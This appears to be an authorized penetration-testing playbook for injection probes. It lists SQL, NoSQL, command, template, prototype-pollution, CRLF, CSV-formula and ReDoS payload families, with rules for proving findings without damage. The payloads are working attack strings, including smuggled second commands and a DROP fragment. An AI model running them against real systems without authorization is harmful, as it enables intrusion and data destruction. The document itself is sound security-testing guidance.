# Playbook - injection probes

**Spec:** `specs/05` · **Requires:** authorized environment · **Safety rule:** prove,
don't destroy - boolean/time-based proofs only.

## Order of operations

1. **From the ledger:** the endpoints whose handlers read injectable sinks (the static
   pass marks them "injection candidate: <field> → <sink>"). Probe those first -
   targeted beats blind fuzzing.
2. **Baseline first:** one clean request, record the response and timing.
3. **One payload family at a time**, one field at a time, comparing against
   baseline. Noise (fuzzing everything at once) hides signal.

## SQL / query language families

```
Boolean-based (value positions):
  ' OR '1'='1        1 OR 1=1        " OR ""="
  ' OR 1=2           (the false twin - response must differ from the true twin)
Time-based (blind):
  ' AND SLEEP(5)--   ; WAITFOR DELAY (MSSQL)   || pg_sleep(5) (Postgres)
  { $ne: 1 } / { $gt: "" }   (NoSQL document stores)
Identifier positions (sort/column/table params):
  id                 id--                          (comment tails)
  (column)           users.password               (schema-qualified)
  1;DROP             (only if boolean/time proofs failed - prefer harmless: 1;(SELECT 1))
```

Rules:

- The **true/false twin** technique proves injection without any destructive payload:
  if `' OR '1'='1` and `' OR '1'='2` produce different responses, injection is
  proven.
- Time-based: run each timing payload twice with a baseline; confirm the delta is
  the sleep, not load.
- `sqlmap` only on prefixed test data with `--batch --level=1 --risk=1
  --technique=B` (add `T` when blind) and `--threads=1`; prefer manual proof for
  the finding - tool output goes to `tool-output/`.

## Command injection families

```
; echo <nonce>          | echo <nonce>          && echo <nonce>
`echo <nonce>`          $(echo <nonce>)
newline-separated second commands; | powershell variants on Windows targets
```

Use a **unique nonce per probe**; its appearance in the response (or a DNS/time
canary) is the proof. No file writes, no reverse shells - echo is enough.

## Template injection (SSTI) families

```
${7*7}          {{7*7}}         <%= 7*7 %>       #{7*7}
${{7*7}}        {7*7}           {{7*'7'}}        #(7*7)
```

A response containing `49` (or `7777777`) is the proof. Follow with a read-only
canary (list a directory) only if needed to establish severity - never with writes.

## Prototype pollution (JS)

```
Body: {"__proto__.polluted": "yes"}  → then check a reflected object or a
subsequent request's behavior for the polluted key
Merge chains: {"constructor.prototype.polluted": "yes"}
```

## Deserialization

Prove with the smallest possible marker (a class that echoes, a sleep gadget);
exploit chains are the severity escalation, not the requirement.

## CRLF / header / log

```
%0d%0aInjected-Header: x        in any value that reaches a header or a log line
=cmd|'/c calc'!A0                (CSV formula, in exported cells)
```

## ReDoS

A crafted slow input (e.g., long non-matching runs against nested-quantifier
patterns the static pass flagged) with a measured response-time delta. Keep the
delta bounded (5-10s) - prove DoS with a factor, not an outage.

## Evidence

Per hit: baseline request/response, payload request/response (or timing table with
two runs each), and the static trace (field → sink, file:line). Findings cite the
manual proof; `tool-output/` keeps raw scanner logs.

## Common outcomes

- Time-based blind SQLi in a sort/filter param: Critical (identifier position was
  never parameterized)
- Command injection in a filename/label: Critical
- SSTI in email/document templating: Critical
- Prototype pollution → privilege escalation: High
- ReDoS on a public endpoint: Medium
